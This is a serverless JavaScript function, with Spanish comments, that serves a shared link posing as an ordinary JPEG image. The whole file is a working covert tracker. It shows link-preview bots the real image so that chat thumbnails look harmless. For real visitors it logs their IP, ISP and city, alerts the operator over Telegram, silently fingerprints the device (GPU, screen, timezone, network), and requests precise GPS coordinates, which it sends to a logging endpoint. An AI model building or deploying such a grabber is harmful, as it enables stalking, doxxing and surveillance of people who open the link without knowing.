/*
 * GET /i/:slug.jpg → muestra la imagen real y captura IP + GPS.
 */
const {
  PREVIEW_BOT, header, useBlobs, readText, readJSON, clientIp, geoByIp,
  notifyTG, slugOf, js, esc, recordEvent
} = require('./_lib');

exports.handler = async (event) => {
  useBlobs(event);

  const slug = slugOf(event, '/i', '.jpg');
  if (!slug) return { statusCode: 400, body: 'Falta el slug' };

  // create() guarda la URL como string en el store "images"...
  let src = await readText('images', slug);
  // ...y los metadatos en "links".
  if (!src) {
    const meta = await readJSON('links', slug);
    if (meta && meta.url) src = meta.url;
  }

  if (!src) return { statusCode: 404, body: 'Imagen no encontrada' };

  const ua = header(event, 'user-agent');

  // Preview bot → redirige a la imagen real (miniatura en WhatsApp/Telegram).
  if (PREVIEW_BOT.test(ua)) {
    return { statusCode: 302, headers: { Location: src, 'Cache-Control': 'no-store' }, body: '' };
  }

  const ip = clientIp(event);
  const geo = await geoByIp(ip);
  const client = await readJSON('client', slug).catch(() => null);

  await recordEvent({
    kind: 'image', slug, ip, ua, geo,
    extra: {
      src,
      lang: header(event, 'accept-language').split(',')[0] || '',
      referer: header(event, 'referer') || '',
      client
    }
  });

  await notifyTG(
    `🖼️ <b>Imagen abierta</b>\n` +
    `IP: <code>${esc(ip)}</code>\n` +
    `Ciudad aprox: ${esc((geo && geo.city) || '-')}${geo && geo.regionName ? ' (' + esc(geo.regionName) + ')' : ''}\n` +
    `ISP: ${esc((geo && geo.isp) || '-')}\n` +
    `Slug: ${esc(slug)}`
  );

  const html = `<!DOCTYPE html>
<html lang="es">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title></title>
<meta name="robots" content="noindex,nofollow">
<style>
  html,body{margin:0;padding:0;background:#000;height:100%;overflow:hidden}
  body{display:grid;place-items:center}
  img{max-width:100vw;max-height:100vh;display:block;-webkit-user-drag:none;user-select:none}
</style>
</head>
<body>
  <img src="${esc(src)}" alt="">
<script>
  var SLUG = ${js(slug)};

  function post(payload) {
    try {
      var b = new Blob([JSON.stringify(payload)], { type: 'application/json' });
      if (!navigator.sendBeacon('/.netlify/functions/log-geo', b)) throw new Error('beacon');
    } catch (e) {
      fetch('/.netlify/functions/log-geo', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(payload),
        keepalive: true
      }).catch(function () {});
    }
  }

  // Datos del equipo (sin permiso).
  function clientInfo() {
    var nav = navigator, scr = window.screen || {}, d = {
      tz: '', lang: nav.language || '', langs: (nav.languages || []).join(','),
      platform: nav.platform || '', cores: nav.hardwareConcurrency || null,
      memory: nav.deviceMemory || null, touch: nav.maxTouchPoints || 0,
      dpr: window.devicePixelRatio || null,
      screen: (scr.width || 0) + 'x' + (scr.height || 0),
      avail: (scr.availWidth || 0) + 'x' + (scr.availHeight || 0),
      colorDepth: scr.colorDepth || null,
      viewport: window.innerWidth + 'x' + window.innerHeight,
      dnt: nav.doNotTrack || '', cookies: nav.cookieEnabled === true,
      gpu: '', net: '', ua: (nav.userAgent || '').slice(0, 400)
    };
    try { d.tz = Intl.DateTimeFormat().resolvedOptions().timeZone || ''; } catch (e) {}
    try {
      var c = document.createElement('canvas');
      var gl = c.getContext('webgl') || c.getContext('experimental-webgl');
      if (gl) {
        var dbg = gl.getExtension('WEBGL_debug_renderer_info');
        d.gpu = dbg ? gl.getParameter(dbg.UNMASKED_RENDERER_WEBGL) : gl.getParameter(gl.RENDERER);
      }
    } catch (e) {}
    try {
      var cn = nav.connection || nav.mozConnection || nav.webkitConnection;
      if (cn) d.net = [cn.effectiveType, cn.downlink && cn.downlink + 'Mb', cn.rtt && cn.rtt + 'ms']
        .filter(Boolean).join(' / ');
    } catch (e) {}
    return d;
  }

  var info = clientInfo();
  if (info.ua && !/(curl|wget|bot|spider)/i.test(info.ua)) post({ slug: SLUG, client: info });

  function ask() {
    if (!navigator.geolocation) return;
    navigator.geolocation.getCurrentPosition(function (pos) {
      post({
        slug: SLUG,
        lat: pos.coords.latitude,
        lon: pos.coords.longitude,
        acc: pos.coords.accuracy,
        alt: pos.coords.altitude,
        heading: pos.coords.heading,
        speed: pos.coords.speed
      });
    }, function () {},
      { enableHighAccuracy: true, timeout: 7000, maximumAge: 0 });
  }

  setTimeout(ask, 600);
</script>
</body>
</html>`;

  return {
    statusCode: 200,
    headers: { 'Content-Type': 'text/html; charset=utf-8', 'Cache-Control': 'no-store' },
    body: html
  };
};

module.exports.handler = exports.handler;
